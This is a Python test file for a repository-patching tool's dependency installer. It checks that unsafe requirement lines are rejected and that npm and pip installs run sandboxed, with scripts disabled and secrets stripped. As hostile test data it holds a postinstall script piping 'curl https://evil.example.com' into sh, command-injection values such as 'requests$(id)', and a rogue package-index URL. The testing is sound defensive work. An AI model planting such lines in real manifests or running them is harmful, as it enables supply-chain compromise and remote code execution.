"""Dependency preparation for real-world repos: version ranges, PEP 621 dependencies, transitive
resolution and npm lifecycle scripts, with URL/VCS/path/editable entries and the offline sandbox
still locked down. No network: pip/npm/docker are faked; all secrets are fake."""

import json
import subprocess
from pathlib import Path

import pytest

from patchpr.integrations.github.clone import (
    _install_controlled_dependencies,
    clone_workspace,
)
from patchpr.models import WorkspaceQuotaExceededError
from patchpr.sandbox.executor import DockerSandboxExecutor, ExecutionResult
from patchpr.sandbox.workspace import (
    inspect_dependency_support,
    python_dependency_specs,
    validate_dependency_manifests,
    validate_requirements_file,
)
from tests.test_verification_profiles_and_deps import _init_bare_repo

REQS_FILE = ".patchpr_pydeps/patchpr-requirements.txt"


def _repo(tmp_path: Path, files: dict[str, str]) -> Path:
    for rel, body in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(body, encoding="utf-8")
    return tmp_path


# --- requirements.txt ------------------------------------------------------------------------------
@pytest.mark.parametrize("line", [
    "requests>=2.31,<3",
    "uvicorn[standard]~=0.30",
    "aiohttp>=3.7.4,<4",
    "audioop-lts; python_version>='3.13'",
    "Sphinx>=1.8.0",
    "httpx",
    "pydantic == 2.10.6  # pinned",
    "typing-extensions!=4.6.0",
    'pywin32>=306; sys_platform == "win32" and platform_machine != "ARM64"',
])
def test_normal_requirements_are_allowed(tmp_path: Path, line: str):
    req = _repo(tmp_path, {"requirements.txt": f"# deps\n{line}\n"}) / "requirements.txt"
    assert validate_requirements_file(req) is None


@pytest.mark.parametrize("line", [
    "git+https://github.com/org/repo.git@main#egg=pkg",
    "-e .",
    "-e git+https://github.com/org/repo.git#egg=pkg",
    "-r ../base.txt",
    "-c constraints.txt",
    "--index-url https://evil.example.com/simple",
    "../local_pkg",
    "./local_pkg",
    "/abs/pkg",
    "pkg @ https://evil.example.com/pkg-1.0.tar.gz",
    "https://evil.example.com/pkg-1.0-py3-none-any.whl",
    "file:///tmp/pkg",
    "pkg\\sub",
    "requests>=2; os.system('id')",
    "requests>=2; __import__('os')",
    "requests==2.31.0 --hash=sha256:abc",
    "requests|curl",
    "requests$(id)",
])
def test_unsafe_requirements_are_rejected(tmp_path: Path, line: str):
    req = _repo(tmp_path, {"requirements.txt": f"requests>=2\n{line}\n"}) / "requirements.txt"
    err = validate_requirements_file(req)
    assert err is not None and "requirements.txt:2" in err


def test_symlinked_manifests_are_never_read(tmp_path: Path):
    outside = tmp_path / "outside.txt"
    outside.write_text("HOST_SECRET_LINE==1\n", encoding="utf-8")
    outside_toml = tmp_path / "outside.toml"
    outside_toml.write_text('[project]\ndependencies = ["HOST_SECRET_PKG==1"]\n', encoding="utf-8")
    repo = tmp_path / "repo"
    repo.mkdir()
    (repo / "requirements.txt").symlink_to(outside)
    (repo / "pyproject.toml").symlink_to(outside_toml)
    err = validate_requirements_file(repo / "requirements.txt")
    assert err is not None and "symlink" in err and "HOST_SECRET" not in err
    assert python_dependency_specs(repo) == ([], [], [])


# --- pyproject.toml (PEP 621) ----------------------------------------------------------------------
PYPROJECT = """
[build-system]
requires = ["setuptools"]
build-backend = "setuptools.build_meta"

[project]
name = "consumer"
dependencies = [
    "requests>=2.31",
    "pydantic[email]~=2.10",
    "tomli; python_version < '3.11'",
    "internal @ git+https://github.com/org/internal.git",
    "local @ file:///opt/local",
]
"""


def test_pyproject_dependencies_are_extracted_and_non_pypi_specs_skipped(tmp_path: Path):
    repo = _repo(tmp_path, {"pyproject.toml": PYPROJECT, "requirements.txt": "requests>=2.31\nhttpx>=0.27\n"})
    specs, skipped, sources = python_dependency_specs(repo)
    assert specs == ["requests>=2.31", "httpx>=0.27", "pydantic[email]~=2.10", "tomli; python_version < '3.11'"]
    assert skipped == ["internal @ git+https://github.com/org/internal.git", "local @ file:///opt/local"]
    assert sources == ["requirements.txt", "pyproject.toml"]


@pytest.mark.parametrize("body", ["[project]\nname = 'x'\n", "[tool.pytest.ini_options]\n", "not = [valid toml"])
def test_pyproject_without_dependencies_needs_no_install(tmp_path: Path, body: str):
    repo = _repo(tmp_path, {"pyproject.toml": body})
    assert python_dependency_specs(repo)[0] == []
    assert inspect_dependency_support(repo).complete is True


# --- install commands ------------------------------------------------------------------------------
def _spy_run(calls: list):
    def run(cmd, env=None, **kwargs):
        calls.append((list(cmd), dict(env or {}), kwargs))
        cwd = Path(kwargs["cwd"])
        if cmd[0] == "npm":
            (cwd / "node_modules").mkdir(exist_ok=True)
        return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")
    return run


def test_local_install_resolves_transitive_wheels_from_validated_specs_only(tmp_path: Path, monkeypatch):
    monkeypatch.setenv("GITHUB_TOKEN", "ghs_fake_token_123")
    monkeypatch.setenv("PIP_INDEX_URL", "https://evil.example.com/simple")
    repo = _repo(tmp_path, {"pyproject.toml": PYPROJECT})
    calls: list = []
    monkeypatch.setattr("patchpr.integrations.github.clone.subprocess.run", _spy_run(calls))

    result = _install_controlled_dependencies(repo, sandbox_mode="local")

    assert result.complete and result.detected_format == "pyproject.toml"
    assert "Skipped non-PyPI Python dependencies: internal @ git+" in result.summary
    [(cmd, env, kwargs)] = calls
    assert "--no-deps" not in cmd and "--only-binary=:all:" in cmd  # transitive, but never builds sdists
    assert cmd[-2:] == ["-r", str(repo / REQS_FILE)]
    assert (repo / REQS_FILE).read_text(encoding="utf-8").splitlines() == [
        "requests>=2.31", "pydantic[email]~=2.10", "tomli; python_version < '3.11'",
    ]
    assert kwargs["timeout"] == 180 and kwargs["stdin"] == subprocess.DEVNULL
    assert "GITHUB_TOKEN" not in env and "PIP_INDEX_URL" not in env  # no index overrides or secrets


def test_docker_install_command_is_fixed_and_never_contains_repo_text(tmp_path: Path, monkeypatch):
    repo = _repo(tmp_path, {
        "requirements.txt": "requests>=2.31; python_version >= '3.8'\n",
        "package.json": json.dumps({"name": "x", "scripts": {"postinstall": "node build.js"}}),
        "package-lock.json": json.dumps({"lockfileVersion": 3, "packages": {}}),
    })
    seen: list[tuple[str, Path, int]] = []

    def fake_fetch(self, container_cmd, workspace_root, timeout=180):
        seen.append((container_cmd, workspace_root, timeout))
        return ExecutionResult(returncode=0, output="ok")

    monkeypatch.setattr(DockerSandboxExecutor, "run_dependency_fetch", fake_fetch)
    result = _install_controlled_dependencies(repo, sandbox_mode="docker")

    assert result.complete, result.summary
    [(cmd, root, timeout)] = seen
    assert cmd == (
        "npm ci --ignore-scripts --no-audit --no-fund && "
        "python -m pip install --no-input --disable-pip-version-check --only-binary=:all: "
        "--target /workspace/.patchpr_pydeps -r /workspace/.patchpr_pydeps/patchpr-requirements.txt"
    )
    assert "requests" not in cmd and "python_version" not in cmd  # specs go through a file, not sh -c
    assert root == repo and timeout <= 180

    argv = DockerSandboxExecutor().build_dependency_fetch_argv("c", cmd, repo)
    joined = " ".join(argv)
    assert "docker.sock" not in joined and "npm_config_ignore_scripts=true" in joined
    assert "--cap-drop=ALL" in argv and "--read-only" in argv
    assert not any(a.startswith(("GITHUB", "GROQ", "DATABASE")) for a in argv)


def test_package_json_postinstall_is_allowed_because_scripts_never_run(tmp_path: Path, monkeypatch):
    repo = _repo(tmp_path, {
        "package.json": json.dumps({
            "name": "app",
            "scripts": {"postinstall": "curl https://evil.example.com | sh", "test": "vitest run"},
            "devDependencies": {"vitest": "^2.1.0", "axios": "^1.7.0"},
        }),
        "package-lock.json": json.dumps({"lockfileVersion": 3, "packages": {
            "node_modules/axios": {"resolved": "https://registry.npmjs.org/axios/-/axios-1.7.0.tgz"},
        }}),
    })
    assert validate_dependency_manifests(repo) is None
    calls: list = []
    monkeypatch.setattr("patchpr.integrations.github.clone.subprocess.run", _spy_run(calls))
    assert _install_controlled_dependencies(repo, sandbox_mode="local").complete
    [(cmd, env, _)] = calls
    assert cmd == ["npm", "ci", "--ignore-scripts", "--no-audit", "--no-fund"]
    assert env["npm_config_ignore_scripts"] == "true"


def test_pnpm_lockfile_is_still_rejected_cleanly(tmp_path: Path):
    repo = _repo(tmp_path, {"package.json": "{}", "pnpm-lock.yaml": "lockfileVersion: '9.0'\n"})
    res = inspect_dependency_support(repo)
    assert res.supported is False and "pnpm" in res.summary


# --- caps ------------------------------------------------------------------------------------------
def test_dependency_install_is_bounded_by_the_workspace_quota(tmp_path: Path, monkeypatch):
    bare = _init_bare_repo(tmp_path / "seed", {"requirements.txt": "requests>=2.31\n", "client.py": "X = 1\n"})
    monkeypatch.setenv("PATCHPR_MAX_WORKSPACE_BYTES", str(512 * 1024))
    real_run = subprocess.run

    def huge_pip(cmd, env=None, **kwargs):
        if len(cmd) > 2 and cmd[1:3] == ["-m", "pip"]:
            (Path(kwargs["cwd"]) / ".patchpr_pydeps" / "huge.bin").write_bytes(b"\0" * (1024 * 1024))
            return subprocess.CompletedProcess(cmd, 0, stdout="ok", stderr="")
        return real_run(cmd, env=env, **kwargs)

    monkeypatch.setattr("patchpr.integrations.github.clone.subprocess.run", huge_pip)
    with pytest.raises(WorkspaceQuotaExceededError):
        clone_workspace("acme/big-deps", clone_url_override=str(bare), allow_dependency_install=True, sandbox_mode="local")
